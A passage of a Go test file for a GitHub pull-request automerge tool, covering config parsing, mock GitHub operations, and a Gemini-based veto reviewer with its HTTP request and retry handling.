package main

import (
	"bytes"
	"context"
	"encoding/json/v2"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/kachick/workflows/internal/leakcheck"
	"github.com/kachick/workflows/internal/workflowmeta"
)

type noopLeakChecker struct{}

func (noopLeakChecker) Check(_ context.Context, _ string) error { return nil }

func TestMain(m *testing.M) {
	// Keep unit tests hermetic when betterleaks is not in PATH (e.g. Nix checkPhase).
	// Real betterleaks execution is covered in internal/leakcheck tests.
	outputLeakChecker = noopLeakChecker{}
	os.Exit(m.Run())
}

func TestParseConfigDefaults(t *testing.T) {
	cfg, err := parseConfig([]string{})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	if cfg.MergeMethod != "squash" {
		t.Errorf("expected default merge-method 'squash', got %q", cfg.MergeMethod)
	}
	if !slices.Equal(cfg.AllowedBots, defaultAllowedBots) {
		t.Errorf("expected default allowed bots, got %v", cfg.AllowedBots)
	}
	if cfg.LLMVeto {
		t.Errorf("expected default llm-veto false, got %v", cfg.LLMVeto)
	}
	if cfg.GeminiAPIKey != "" {
		t.Errorf("expected default gemini-api-key empty, got %q", cfg.GeminiAPIKey)
	}
	if cfg.GeminiModel != "gemini-helium" {
		t.Errorf("expected default gemini-model 'gemini-helium', got %q", cfg.GeminiModel)
	}
	if cfg.GeminiThinkingLevel != "medium" {
		t.Errorf("expected default gemini-thinking-level 'medium', got %q", cfg.GeminiThinkingLevel)
	}
	if cfg.GeminiServiceTier != "flex" {
		t.Errorf("expected default gemini-service-tier 'flex', got %q", cfg.GeminiServiceTier)
	}
	if cfg.Reviewer != "" {
		t.Errorf("expected default reviewer empty, got %q", cfg.Reviewer)
	}
}

func TestParseConfigFlags(t *testing.T) {
	t.Setenv("OSV_SCANNER", "false")
	t.Setenv("MERGE_METHOD", "merge")
	t.Setenv("GEMINI_THINKING_LEVEL", "high")
	t.Setenv("GEMINI_SERVICE_TIER", "flex")
	args := []string{
		"--merge-method=rebase",
		"--allowed-bots=custom-bot,another-bot",
		"--llm-veto=true",
		"--osv-scanner=true",
		"--gemini-model=custom-model",
		"--gemini-thinking-level=low",
		"--gemini-service-tier=",
		"--reviewer=custom-reviewer",
	}

	cfg, err := parseConfig(args)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	if cfg.MergeMethod != "rebase" {
		t.Errorf("expected 'rebase', got %q", cfg.MergeMethod)
	}
	expectedBots := []string{"custom-bot", "another-bot"}
	if !slices.Equal(cfg.AllowedBots, expectedBots) {
		t.Errorf("expected %v, got %v", expectedBots, cfg.AllowedBots)
	}
	if !cfg.LLMVeto {
		t.Errorf("expected llm-veto true, got %v", cfg.LLMVeto)
	}
	if !cfg.OSVScanner {
		t.Errorf("expected explicit --osv-scanner=true to override OSV_SCANNER=false")
	}
	if cfg.GeminiModel != "custom-model" {
		t.Errorf("expected gemini-model 'custom-model', got %q", cfg.GeminiModel)
	}
	if cfg.GeminiThinkingLevel != "low" {
		t.Errorf("expected gemini-thinking-level 'low', got %q", cfg.GeminiThinkingLevel)
	}
	if cfg.GeminiServiceTier != "" {
		t.Errorf("expected explicit empty --gemini-service-tier to override env, got %q", cfg.GeminiServiceTier)
	}
	if cfg.Reviewer != "custom-reviewer" {
		t.Errorf("expected reviewer 'custom-reviewer', got %q", cfg.Reviewer)
	}
}

func TestParseConfigInvalidValues(t *testing.T) {
	t.Run("invalid merge-method", func(t *testing.T) {
		if _, err := parseConfig([]string{"--merge-method=invalid"}); err == nil {
			t.Errorf("expected error for invalid merge-method, got nil")
		}
	})
	t.Run("invalid LLM_VETO env", func(t *testing.T) {
		t.Setenv("LLM_VETO", "yes")
		if _, err := parseConfig(nil); err == nil {
			t.Errorf("expected error for invalid LLM_VETO, got nil")
		}
	})
	t.Run("invalid OSV_SCANNER env", func(t *testing.T) {
		t.Setenv("OSV_SCANNER", "not-a-bool")
		if _, err := parseConfig(nil); err == nil {
			t.Errorf("expected error for invalid OSV_SCANNER, got nil")
		}
	})
}

func TestParseConfigEnvFallback(t *testing.T) {
	t.Setenv("MERGE_METHOD", "merge")
	t.Setenv("ALLOWED_BOTS", "env-bot")
	t.Setenv("LLM_VETO", "true")
	t.Setenv("GEMINI_API_KEY", "env-api-key")
	t.Setenv("GEMINI_MODEL", "env-model")
	t.Setenv("GEMINI_THINKING_LEVEL", "high")
	t.Setenv("GEMINI_SERVICE_TIER", "priority")
	t.Setenv("REVIEWER", "env-reviewer")

	cfg, err := parseConfig([]string{})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	if cfg.MergeMethod != "merge" {
		t.Errorf("expected merge-method from env, got %q", cfg.MergeMethod)
	}
	expectedBots := []string{"env-bot"}
	if !slices.Equal(cfg.AllowedBots, expectedBots) {
		t.Errorf("expected %v, got %v", expectedBots, cfg.AllowedBots)
	}
	if !cfg.LLMVeto {
		t.Errorf("expected llm-veto from env, got %v", cfg.LLMVeto)
	}
	if cfg.GeminiAPIKey != "env-api-key" {
		t.Errorf("expected gemini-api-key from env, got %q", cfg.GeminiAPIKey)
	}
	if cfg.GeminiModel != "env-model" {
		t.Errorf("expected gemini-model from env, got %q", cfg.GeminiModel)
	}
	if cfg.GeminiThinkingLevel != "high" {
		t.Errorf("expected gemini-thinking-level from env, got %q", cfg.GeminiThinkingLevel)
	}
	if cfg.GeminiServiceTier != "priority" {
		t.Errorf("expected gemini-service-tier from env, got %q", cfg.GeminiServiceTier)
	}
	if cfg.Reviewer != "env-reviewer" {
		t.Errorf("expected reviewer from env, got %q", cfg.Reviewer)
	}

	t.Run("explicit empty env vars override defaults", func(t *testing.T) {
		t.Setenv("GEMINI_THINKING_LEVEL", "")
		t.Setenv("GEMINI_SERVICE_TIER", "")

		cfg, err := parseConfig([]string{})
		if err != nil {
			t.Fatalf("unexpected error: %v", err)
		}
		if cfg.GeminiThinkingLevel != "" {
			t.Errorf("expected empty gemini-thinking-level from env, got %q", cfg.GeminiThinkingLevel)
		}
		if cfg.GeminiServiceTier != "" {
			t.Errorf("expected empty gemini-service-tier from env, got %q", cfg.GeminiServiceTier)
		}
	})
}

func TestParseAllowedBots(t *testing.T) {
	tests := []struct {
		input    string
		expected []string
	}{
		{input: "", expected: defaultAllowedBots},
		{input: "   ", expected: defaultAllowedBots},
		{input: "bot1, bot2 , ,bot3", expected: []string{"bot1", "bot2", "bot3"}},
	}

	for _, tc := range tests {
		got := parseAllowedBots(tc.input)
		if !slices.Equal(got, tc.expected) {
			t.Errorf("parseAllowedBots(%q) = %v, want %v", tc.input, got, tc.expected)
		}
	}
}

const validRenovateBody = "This PR contains the following updates:\n\n| Package | Update | Change |\n|---|---|---|\n| [foo](https://example.com) | minor | `1.0.0` -> `1.1.0` |\n"

type mockRunner struct {
	prs                  []PullRequest
	preserveEmptyState   bool
	fetchPRResponses     map[int][]*PullRequest
	fetchPRErrOn         map[int]error
	fetchPRCalls         map[int]int
	diffs                map[int]string
	fetchErr             error
	diffErrOn            map[int]error
	ensuredLabels        []string
	addedLabels          map[int][]string
	mergedPRs            []int
	mergedHeadOIDs       map[int]string
	mergeErrOn           map[int]error
	comments             map[int][]string
	commentErrOn         map[int]error
	requestedChanges     map[int][]string
	requestChangesErrOn  map[int]error
	requestedReviewers   map[int][]string
	requestReviewerErrOn map[int]error
}

func (m *mockRunner) FetchOpenPRs(ctx context.Context) ([]PullRequest, error) {
	if m.fetchErr != nil {
		return nil, m.fetchErr
	}
	return m.prs, nil
}

func (m *mockRunner) FetchPR(ctx context.Context, number int) (*PullRequest, error) {
	if m.fetchPRCalls == nil {
		m.fetchPRCalls = make(map[int]int)
	}
	m.fetchPRCalls[number]++

	if err, ok := m.fetchPRErrOn[number]; ok {
		return nil, err
	}

	if responses, ok := m.fetchPRResponses[number]; ok && len(responses) > 0 {
		callIdx := m.fetchPRCalls[number] - 1
		var resp *PullRequest
		if callIdx < len(responses) {
			resp = responses[callIdx]
		} else {
			resp = responses[len(responses)-1]
		}
		if resp == nil {
			return nil, nil
		}
		cp := *resp
		if !m.preserveEmptyState && cp.State == "" {
			cp.State = "OPEN"
		}
		return &cp, nil
	}

	for _, pr := range m.prs {
		if pr.Number == number {
			if !m.preserveEmptyState && pr.State == "" {
				pr.State = "OPEN"
			}
			return &pr, nil
		}
	}
	return nil, fmt.Errorf("pr %d not found", number)
}

func (m *mockRunner) FetchPRDiff(ctx context.Context, number int) (string, error) {
	if err, ok := m.diffErrOn[number]; ok {
		return "", err
	}
	if diff, ok := m.diffs[number]; ok {
		return diff, nil
	}
	return "diff --git a/go.mod b/go.mod\n+example", nil
}

func (m *mockRunner) EnsureLabel(ctx context.Context, name, description, color string) error {
	m.ensuredLabels = append(m.ensuredLabels, name)
	return nil
}

func (m *mockRunner) AddLabelToPR(ctx context.Context, number int, label string) error {
	if m.addedLabels == nil {
		m.addedLabels = make(map[int][]string)
	}
	m.addedLabels[number] = append(m.addedLabels[number], label)
	return nil
}

func (m *mockRunner) MergePR(ctx context.Context, number int, method string, headRefOID string) error {
	if err, ok := m.mergeErrOn[number]; ok {
		return err
	}
	if m.mergedHeadOIDs == nil {
		m.mergedHeadOIDs = make(map[int]string)
	}
	m.mergedPRs = append(m.mergedPRs, number)
	m.mergedHeadOIDs[number] = headRefOID
	return nil
}

func (m *mockRunner) CommentPR(ctx context.Context, number int, body string) (string, error) {
	if err, ok := m.commentErrOn[number]; ok {
		return "", err
	}
	if m.comments == nil {
		m.comments = make(map[int][]string)
	}
	m.comments[number] = append(m.comments[number], body)
	return fmt.Sprintf("https://github.com/kachick/workflows/pull/%d#issuecomment-%d", number, len(m.comments[number])), nil
}

func (m *mockRunner) RequestChangesPR(ctx context.Context, number int, body string) error {
	if err, ok := m.requestChangesErrOn[number]; ok {
		return err
	}
	if m.requestedChanges == nil {
		m.requestedChanges = make(map[int][]string)
	}
	m.requestedChanges[number] = append(m.requestedChanges[number], body)
	return nil
}

func (m *mockRunner) RequestReviewer(ctx context.Context, number int, reviewer string) error {
	if err, ok := m.requestReviewerErrOn[number]; ok {
		return err
	}
	if m.requestedReviewers == nil {
		m.requestedReviewers = make(map[int][]string)
	}
	m.requestedReviewers[number] = append(m.requestedReviewers[number], reviewer)
	return nil
}

type vetoDecision struct {
	Veto   bool
	Reason string
}

type mockReviewer struct {
	mu         sync.Mutex
	reviews    map[int]vetoDecision
	reviewErrs map[int]error
	calledOn   []int
	onReview   func(ctx context.Context, pr PullRequest, diff string) (bool, string, error)
}

func (m *mockReviewer) ReviewPR(ctx context.Context, pr PullRequest, diff string) (bool, string, error) {
	m.mu.Lock()
	m.calledOn = append(m.calledOn, pr.Number)
	onReview := m.onReview
	m.mu.Unlock()

	if onReview != nil {
		return onReview(ctx, pr, diff)
	}
	if err, ok := m.reviewErrs[pr.Number]; ok {
		return false, "", err
	}
	if decision, ok := m.reviews[pr.Number]; ok {
		return decision.Veto, decision.Reason, nil
	}
	return false, "default mock pass", nil
}

func (m *mockReviewer) calledPRs() []int {
	m.mu.Lock()
	defer m.mu.Unlock()
	copied := slices.Clone(m.calledOn)
	slices.Sort(copied)
	return copied
}

type mockVulnDecision struct {
	Veto    bool
	Skipped bool
	Reason  string
}

type mockVulnScanner struct {
	scans    map[int]mockVulnDecision
	scanErrs map[int]error
	calledOn []int
}

func (m *mockVulnScanner) ScanPR(ctx context.Context, pr PullRequest, diff string) (bool, bool, string, error) {
	m.calledOn = append(m.calledOn, pr.Number)
	if err, ok := m.scanErrs[pr.Number]; ok {
		return false, false, "", err
	}
	if decision, ok := m.scans[pr.Number]; ok {
		return decision.Veto, decision.Skipped, decision.Reason, nil
	}
	return false, false, "default mock vuln pass", nil
}

func TestExecute(t *testing.T) {
	validChecks := []StatusCheckItem{
		{Status: "COMPLETED", Conclusion: "SUCCESS"},
	}

	runner := &mockRunner{
		prs: []PullRequest{
			{
				Number:            101,
				Title:             "Renovate PR",
				Body:              validRenovateBody,
				Author:            Author{Login: "app/renovate"},
				HeadRefOID:        "sha101",
				BaseRefName:       "main",
				Mergeable:         "MERGEABLE",
				StatusCheckRollup: validChecks,
			},
			{
				Number:            102,
				Title:             "Draft PR",
				Body:              validRenovateBody,
				Author:            Author{Login: "app/renovate"},
				HeadRefOID:        "sha102",
				BaseRefName:       "main",
				IsDraft:           true,
				Mergeable:         "MERGEABLE",
				StatusCheckRollup: validChecks,
			},
			{
				Number:            103,
				Title:             "Samuebot PR",
				Author:            Author{Login: "app/samuebot"},
				HeadRefOID:        "sha103",
				BaseRefName:       "main",
				Mergeable:         "MERGEABLE",
				StatusCheckRollup: validChecks,
			},
		},
		mergeErrOn: map[int]error{
			101: errors.New("simulated merge conflict"),
		},
	}

	cfg := &Config{
		AllowedBots: defaultAllowedBots,
		MergeMethod: "squash",
		Reviewer:    "kachick",
	}

	err := execute(context.Background(), cfg, runner, nil, nil, workflowmeta.Metadata{})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	// 101 should fail, 102 is skipped (draft), 103 should succeed
	expectedMerged := []int{103}
	if !slices.Equal(runner.mergedPRs, expectedMerged) {
		t.Errorf("expected merged PRs %v, got %v", expectedMerged, runner.mergedPRs)
	}
}

func TestExecuteNoOpenPRs(t *testing.T) {
	runner := &mockRunner{prs: []PullRequest{}}
	cfg := &Config{AllowedBots: defaultAllowedBots, MergeMethod: "squash"}
	if err := execute(context.Background(), cfg, runner, nil, nil, workflowmeta.Metadata{}); err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
}

func TestExecuteLLMVeto(t *testing.T) {
	validChecks := []StatusCheckItem{
		{Status: "COMPLETED", Conclusion: "SUCCESS"},
	}

	prs := []PullRequest{
		{
			Number:            201,
			Title:             "Safe renovate PR",
			Body:              validRenovateBody,
			Author:            Author{Login: "app/renovate"},
			HeadRefOID:        "sha201",
			BaseRefName:       "main",
			Mergeable:         "MERGEABLE",
			StatusCheckRollup: validChecks,
		},
		{
			Number:            202,
			Title:             "Breaking renovate PR",
			Body:              validRenovateBody,
			Author:            Author{Login: "app/renovate"},
			HeadRefOID:        "sha202",
			BaseRefName:       "main",
			Mergeable:         "MERGEABLE",
			StatusCheckRollup: validChecks,
		},
		{
			Number:            203,
			Title:             "Flaky API renovate PR",
			Body:              validRenovateBody,
			Author:            Author{Login: "app/renovate"},
			HeadRefOID:        "sha203",
			BaseRefName:       "main",
			Mergeable:         "MERGEABLE",
			StatusCheckRollup: validChecks,
		},
		{
			Number:            204,
			Title:             "Diff error renovate PR",
			Body:              validRenovateBody,
			Author:            Author{Login: "app/renovate"},
			HeadRefOID:        "sha204",
			BaseRefName:       "main",
			Mergeable:         "MERGEABLE",
			StatusCheckRollup: validChecks,
		},
	}

	runner := &mockRunner{
		prs: prs,
		diffErrOn: map[int]error{
			204: errors.New("simulated git diff error"),
		},
	}

	reviewer := &mockReviewer{
		reviews: map[int]vetoDecision{
			201: {Veto: false, Reason: "clean patch update"},
			202: {Veto: true, Reason: "breaking change found in release notes"},
		},
		reviewErrs: map[int]error{
			203: errors.New("gemini api 503 rate limit"),
		},
	}

	cfg := &Config{
		AllowedBots:  defaultAllowedBots,
		MergeMethod:  "squash",
		LLMVeto:      true,
		GeminiAPIKey: "dummy-key",
		GeminiModel:  "gemini-3.8-flash",
		Reviewer:     "kachick",
	}

	err := execute(context.Background(), cfg, runner, reviewer, nil, workflowmeta.Metadata{})
	if err == nil {
		t.Fatal("expected error when LLM veto fails for PR 203, got nil")
	}
	if !strings.Contains(err.Error(), "PR #203") {
		t.Errorf("expected error to mention PR #203, got %v", err)
	}

	// 201: pass (merged)
	// 202: veto (skipped, labeled)
	// 203: review error (not merged, not labeled, reported as error)
	// 204: diff error (skipped gracefully)
	expectedMerged := []int{201}
	if !slices.Equal(runner.mergedPRs, expectedMerged) {
		t.Errorf("expected merged PRs %v, got %v", expectedMerged, runner.mergedPRs)
	}

	expectedCalled := []int{201, 202, 203}
	if got := reviewer.calledPRs(); !slices.Equal(got, expectedCalled) {
		t.Errorf("expected reviewer called on %v, got %v", expectedCalled, got)
	}

	// 202 should be marked with automerge:vetoed label
	if !slices.Equal(runner.addedLabels[202], []string{vetoLabelName}) {
		t.Errorf("expected PR 202 to have label %v, got %v", []string{vetoLabelName}, runner.addedLabels[202])
	}
	if !slices.Contains(runner.ensuredLabels, vetoLabelName) {
		t.Errorf("expected ensuredLabels to contain %q, got %v", vetoLabelName, runner.ensuredLabels)
	}

	// 201 should have merge comment with passing LLM veto step
	if len(runner.comments[201]) != 1 {
		t.Fatalf("expected 1 comment on PR 201, got %v", runner.comments[201])
	}
	if !strings.Contains(runner.comments[201][0], "- :white_check_mark: LLM veto: no risks detected") {
		t.Errorf("expected PR 201 comment to contain passing LLM veto step, got %q", runner.comments[201][0])
	}

	// 202 should have requested changes review with reason and dismissal guidance
	if len(runner.requestedChanges[202]) != 1 {
		t.Fatalf("expected 1 requested changes review on PR 202, got %v", runner.requestedChanges[202])
	}
	if !strings.Contains(runner.requestedChanges[202][0], "Automerge was vetoed by LLM veto: breaking change found in release notes.") {
		t.Errorf("expected PR 202 requested changes to contain veto header, got %q", runner.requestedChanges[202][0])
	}
	if !strings.Contains(runner.requestedChanges[202][0], "- :x: LLM veto: breaking change found in release notes") {
		t.Errorf("expected PR 202 requested changes to contain veto step, got %q", runner.requestedChanges[202][0])
	}
	if !strings.Contains(runner.requestedChanges[202][0], "As long as this label is attached, automerge will skip this pull request. Remove the label to run automerge again after updating the review bot or pushing new commits.") {
		t.Errorf("expected PR 202 requested changes to contain next-step guidance, got %q", runner.requestedChanges[202][0])
	}
	if !strings.Contains(runner.requestedChanges[202][0], "This review may block merging if the repository requires review approvals. If you still want to merge this pull request, please dismiss this review.") {
		t.Errorf("expected PR 202 requested changes to contain dismissal guidance, got %q", runner.requestedChanges[202][0])
	}
	if !slices.Equal(runner.requestedReviewers[202], []string{"kachick"}) {
		t.Errorf("expected PR 202 to have reviewer kachick, got %v", runner.requestedReviewers[202])
	}
	if len(runner.requestedReviewers[201]) != 0 {
		t.Errorf("expected no reviewer requested on merged PR 201, got %v", runner.requestedReviewers[201])
	}

	// Subsequent runs must skip already vetoed PRs without calling reviewer or spending tokens
	reviewer.calledOn = nil
	runner.prs = []PullRequest{
		{
			Number:            202,
			Title:             "Breaking renovate PR",
			Body:              validRenovateBody,
			Author:            Author{Login: "app/renovate"},
			Mergeable:         "MERGEABLE",
			StatusCheckRollup: validChecks,
			Labels:            []Label{{Name: vetoLabelName}},
		},
	}
	runner.mergedPRs = nil
	if err := execute(context.Background(), cfg, runner, reviewer, nil, workflowmeta.Metadata{}); err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if len(reviewer.calledOn) != 0 {
		t.Errorf("expected reviewer not to be called for vetoed PR, got %v", reviewer.calledOn)
	}
	if len(runner.mergedPRs) != 0 {
		t.Errorf("expected no PRs merged, got %v", runner.mergedPRs)
	}
}

func TestExecuteLLMVetoMissingAPIKey(t *testing.T) {
	validChecks := []StatusCheckItem{
		{Status: "COMPLETED", Conclusion: "SUCCESS"},
	}

	runner := &mockRunner{
		prs: []PullRequest{
			{
				Number:            301,
				Title:             "Renovate PR",
				Body:              validRenovateBody,
				Author:            Author{Login: "app/renovate"},
				Mergeable:         "MERGEABLE",
				StatusCheckRollup: validChecks,
			},
		},
	}

	cfg := &Config{
		AllowedBots:  defaultAllowedBots,
		MergeMethod:  "squash",
		LLMVeto:      true,
		GeminiAPIKey: "", // missing API key
	}

	err := execute(context.Background(), cfg, runner, nil, nil, workflowmeta.Metadata{})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	// Merging should be skipped safely when key is missing to avoid unreviewed merges
	if len(runner.mergedPRs) != 0 {
		t.Errorf("expected 0 merged PRs when API key is missing, got %v", runner.mergedPRs)
	}
}

func TestEvaluateGeminiReport(t *testing.T) {
	tests := []struct {
		name       string
		report     geminiReviewReport
		wantVeto   bool
		wantReason string
	}{
		{
			name: "low risk without findings passes",
			report: geminiReviewReport{
				RiskLevel: "LOW",
				Summary:   "routine patch update",
				Findings:  []geminiFinding{},
			},
			wantVeto:   false,
			wantReason: "routine patch update",
		},
		{
			name: "medium findings pass with summary",
			report: geminiReviewReport{
				RiskLevel: "MEDIUM",
				Summary:   "deprecation warning in comments",
				Findings: []geminiFinding{
					{
						Severity:    "MEDIUM",
						Category:    "deprecation",
						Description: "deprecated function used",
					},
				},
			},
			wantVeto:   false,
			wantReason: "deprecation warning in comments",
		},
		{
			name: "critical risk level triggers veto",
			report: geminiReviewReport{
				RiskLevel: "CRITICAL",
				Summary:   "unannounced core package replacement",
				Findings:  []geminiFinding{},
			},
			wantVeto:   true,
			wantReason: "[CRITICAL] unannounced core package replacement",
		},
		{
			name: "high finding triggers veto and reports details",
			report: geminiReviewReport{
				RiskLevel: "LOW",
				Summary:   "mostly fine but suspicious network call",
				Findings: []geminiFinding{
					{
						Severity:    "HIGH",
						Category:    "suspicious_network",
						Description: "exfiltrates env vars to external domain",
					},
				},
			},
			wantVeto:   true,
			wantReason: "[HIGH] suspicious_network: exfiltrates env vars to external domain",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			gotVeto, gotReason := evaluateGeminiReport(tt.report)
			if gotVeto != tt.wantVeto {
				t.Errorf("evaluateGeminiReport() gotVeto = %v, want %v", gotVeto, tt.wantVeto)
			}
			if gotReason != tt.wantReason {
				t.Errorf("evaluateGeminiReport() gotReason = %q, want %q", gotReason, tt.wantReason)
			}
		})
	}
}

type roundTripFunc func(*http.Request) (*http.Response, error)

func (f roundTripFunc) RoundTrip(r *http.Request) (*http.Response, error) {
	return f(r)
}

func TestGeminiReviewerHTTP(t *testing.T) {
	t.Run("successful approval", func(t *testing.T) {
		server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			if r.Method != http.MethodPost {
				t.Errorf("expected POST, got %s", r.Method)
			}
			if key := r.URL.Query().Get("key"); key != "" {
				t.Errorf("API key must not be in URL query, got %q", key)
			}
			if key := r.Header.Get("x-goog-api-key"); key != "test-api-key" {
				t.Errorf("expected x-goog-api-key header 'test-api-key', got %q", key)
			}

			bodyBytes, err := io.ReadAll(r.Body)
			if err != nil {
				t.Fatalf("failed to read request body: %v", err)
			}
			var reqPayload geminiRequest
			if err := json.Unmarshal(bodyBytes, &reqPayload); err != nil {
				t.Fatalf("failed to unmarshal request payload: %v", err)
			}
			if reqPayload.SystemInstruction == nil || len(reqPayload.SystemInstruction.Parts) == 0 {
				t.Errorf("expected systemInstruction to be set")
			}
			if reqPayload.ServiceTier != "flex" {
				t.Errorf("expected serviceTier 'flex', got %q", reqPayload.ServiceTier)
			}
			if reqPayload.CacheControl == nil || reqPayload.CacheControl.Mode != "OFF" {
				t.Errorf("expected cacheControl.mode 'OFF', got %+v", reqPayload.CacheControl)
			}
			if reqPayload.GenerationConfig.ThinkingConfig == nil || reqPayload.GenerationConfig.ThinkingConfig.ThinkingLevel != "medium" {
				t.Errorf("expected thinkingConfig.thinkingLevel 'medium', got %+v", reqPayload.GenerationConfig.ThinkingConfig)
			}

			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte(`{
				"candidates": [
					{
						"content": {
							"parts": [
								{
									"text": "{\"risk_level\": \"LOW\", \"summary\": \"safe patch update\", \"findings\": []}"
								}
							]
						}
					}
				]
			}`))
		}))
		defer server.Close()

		reviewer := &GeminiReviewer{
			APIKey:        "test-api-key",
			Model:         "gemini-helium",
			ThinkingLevel: "medium",
			ServiceTier:   "flex",
			BaseURL:       server.URL,
			HTTPClient:    server.Client(),
		}

		pr := PullRequest{
			Number: 1,
			Title:  "Bump foo from 1.0.0 to 1.0.1",
			Author: Author{Login: "app/dependabot"},
			Body:   "Release notes: fix bug",
		}

		veto, reason, err := reviewer.ReviewPR(context.Background(), pr, "+some diff")
		if err != nil {
			t.Fatalf("unexpected error: %v", err)
		}
		if veto {
			t.Errorf("expected veto false, got true")
		}
		if reason != "safe patch update" {
			t.Errorf("expected reason 'safe patch update', got %q", reason)
		}
	})

	t.Run("successful veto", func(t *testing.T) {
		server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte(`{
				"candidates": [
					{
						"content": {
							"parts": [
								{
									"text": "{\"risk_level\": \"HIGH\", \"summary\": \"breaking change detected\", \"findings\": [{\"severity\": \"HIGH\", \"category\": \"breaking_change\", \"description\": \"removed foo()\"}]}"
								}
							]
						}
					}
				]
			}`))
		}))
		defer server.Close()

		reviewer := &GeminiReviewer{
			APIKey:        "test-api-key",
			Model:         "gemini-helium",
			ThinkingLevel: "medium",
			ServiceTier:   "flex",
			BaseURL:       server.URL,
			HTTPClient:    server.Client(),
		}

		pr := PullRequest{
			Number: 2,
			Title:  "Bump bar from 1.0.0 to 2.0.0",
			Author: Author{Login: "app/dependabot"},
			Body:   "Breaking changes: removed foo()",
		}

		veto, reason, err := reviewer.ReviewPR(context.Background(), pr, "-foo()\n+bar()")
		if err != nil {
			t.Fatalf("unexpected error: %v", err)
		}
		if !veto {
			t.Errorf("expected veto true, got false")
		}
		if reason != "[HIGH] breaking_change: removed foo()" {
			t.Errorf("expected reason '[HIGH] breaking_change: removed foo()', got %q", reason)
		}
	})

	t.Run("omits serviceTier and thinkingConfig when empty", func(t *testing.T) {
		server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			bodyBytes, err := io.ReadAll(r.Body)
			if err != nil {
				t.Fatalf("failed to read request body: %v", err)
			}
			var raw map[string]any
			if err := json.Unmarshal(bodyBytes, &raw); err != nil {
				t.Fatalf("failed to unmarshal request payload: %v", err)
			}
			if _, ok := raw["serviceTier"]; ok {
				t.Errorf("expected serviceTier to be omitted, got %v", raw["serviceTier"])
			}
			genCfg, _ := raw["generationConfig"].(map[string]any)
			if _, ok := genCfg["thinkingConfig"]; ok {
				t.Errorf("expected thinkingConfig to be omitted, got %v", genCfg["thinkingConfig"])
			}
			if got, ok := genCfg["maxOutputTokens"].(float64); !ok || int(got) != geminiMaxOutputTokens {
				t.Errorf("expected generationConfig.maxOutputTokens %d, got %v", geminiMaxOutputTokens, genCfg["maxOutputTokens"])
			}
			if cacheCfg, ok := raw["cacheControl"].(map[string]any); !ok || cacheCfg["mode"] != "OFF" {
				t.Errorf("expected cacheControl.mode 'OFF', got %v", raw["cacheControl"])
			}

			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte(`{
				"candidates": [
					{
						"content": {
							"parts": [
								{
									"text": "{\"risk_level\": \"LOW\", \"summary\": \"ok\", \"findings\": []}"
								}
							]
						}
					}
				]
			}`))
		}))
		defer server.Close()

		reviewer := &GeminiReviewer{
			APIKey:     "test-api-key",
			Model:      "custom-model",
			BaseURL:    server.URL,
			HTTPClient: server.Client(),
		}

		veto, _, err := reviewer.ReviewPR(context.Background(), PullRequest{Number: 8}, "")
		if err != nil {
			t.Fatalf("unexpected error: %v", err)
		}
		if veto {
			t.Errorf("expected veto false, got true")
		}
	})

	t.Run("bad request returns error without retrying", func(t *testing.T) {
		attempts := 0
		server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			attempts++
			w.WriteHeader(http.StatusBadRequest)
			_, _ = w.Write([]byte("invalid thinkingLevel"))
		}))
		defer server.Close()

		reviewer := &GeminiReviewer{
			APIKey:        "test-api-key",
			Model:         "gemini-helium",
			ThinkingLevel: "invalid",
			ServiceTier:   "flex",
			BaseURL:       server.URL,
			HTTPClient:    server.Client(),
		}

		_, _, err := reviewer.ReviewPR(context.Background(), PullRequest{Number: 9}, "")
		if err == nil {
			t.Fatal("expected error on 400, got nil")
		}
		if attempts != 1 {
			t.Errorf("expected 1 attempt without retrying 400, got %d", attempts)
		}
	})

	t.Run("server error returns error without retrying", func(t *testing.T) {
		attempts := 0
		server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			attempts++
			w.WriteHeader(http.StatusInternalServerError)
			_, _ = w.Write([]byte("Internal Server Error"))
		}))
		defer server.Close()

		reviewer := &GeminiReviewer{
			APIKey:     "test-api-key",
			Model:      "gemini-helium",
			BaseURL:    server.URL,
			HTTPClient: server.Client(),
		}

		pr := PullRequest{Number: 3}
		_, _, err := reviewer.ReviewPR(context.Background(), pr, "")
		if err == nil {
			t.Errorf("expected error on 500, got nil")
		}
		if attempts != 1 {
			t.Errorf("expected 1 attempt without retrying 500, got %d", attempts)
		}
	})

	t.Run("retries on 429 and 503 then succeeds", func(t *testing.T) {
		origInterval := geminiRetryBaseInterval
		geminiRetryBaseInterval = time.Millisecond
		t.Cleanup(func() { geminiRetryBaseInterval = origInterval })

		statuses := []int{http.StatusTooManyRequests, http.StatusServiceUnavailable, http.StatusOK}
		attempts := 0
		server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			status := statuses[attempts]
			attempts++
			w.WriteHeader(status)
			if status == http.StatusOK {
				_, _ = w.Write([]byte(`{
					"candidates": [
						{
							"content": {
								"parts": [
									{
										"text": "{\"risk_level\": \"LOW\", \"summary\": \"ok after retry\", \"findings\": []}"
									}
								]
							}
						}
					]
				}`))
				return
			}
			_, _ = w.Write([]byte("busy"))
		}))
		defer server.Close()

		reviewer := &GeminiReviewer{
			APIKey:     "test-api-key",
			Model:      "gemini-helium",
			BaseURL:    server.URL,
			HTTPClient: server.Client(),
		}

